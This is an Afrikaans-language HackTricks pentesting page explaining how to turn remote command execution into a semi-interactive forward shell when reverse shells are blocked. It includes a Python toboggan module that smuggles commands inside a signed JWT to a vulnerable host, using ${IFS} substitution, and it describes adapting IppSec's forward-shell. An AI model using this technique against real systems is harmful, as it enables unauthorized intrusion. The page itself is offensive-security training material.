# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Deurstuur-shells oor ’n bestaande RCE-kanaal

{{#include ../banners/hacktricks-training.md}}


Wanneer RCE beskikbaar is, maar ’n omgekeerde shell deur ’n brandmuur, NAT of uitgaande filtering geblokkeer word, kan ’n deurstuur-shell oor die RCE-kanaal ’n semi-interaktiewe sessie bied.<sup>[[1]](#references)</sup>

’n Aanbevole hulpmiddel hiervoor is [toboggan](https://github.com/n3rada/toboggan.git), wat ’n opdraguitvoeringsprimitief in ’n interaktiewe sessie omskep.<sup>[[1]](#references)</sup>

Om toboggan te gebruik, skep ’n Python-module wat op die RCE-konteks van jou teikenstelsel afgestem is; die modulekoppelvlak verwag ’n funksie `execute(command, timeout)` wat die opdraguitvoer terugstuur.<sup>[[1]](#references)</sup> ’n Module met die naam `nix.py` kan byvoorbeeld soos volg gestruktureer word:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Voer die module uit met toboggan se huidige opdragreëlvorm:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Dit begin die interaktiewe sessie. Gebruik `toboggan --request burp_request.xml` vir die ingeboude Burp Suite-agterkant; gebruik `toboggan --exec-wrapper '<command_template>'` vir ’n opdragomvou-agterkant.<sup>[[1]](#references)</sup>

Nog ’n moontlikheid is die `IppSec`-implementering van ’n deurstuur-shell [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Jy moet die volgende dele wysig:<sup>[[2]](#references)</sup>

- Die URL van die kwesbare gasheer
- Die voor- en agtervoegsel van jou loonvrag (indien enige)
- Die manier waarop die loonvrag gestuur word (opskrifte? data? bykomende inligting?)

Daarna kan jy **opdragte stuur** of die **`upgrade`-opdrag** gebruik om ’n volledige PTY te kry; die implementering kontroleer die uitvoer met tussenposes van ongeveer 1,3 sekondes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [sleeënbaan](https://github.com/n3rada/toboggan)
- [2] [voorwaartse dop](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
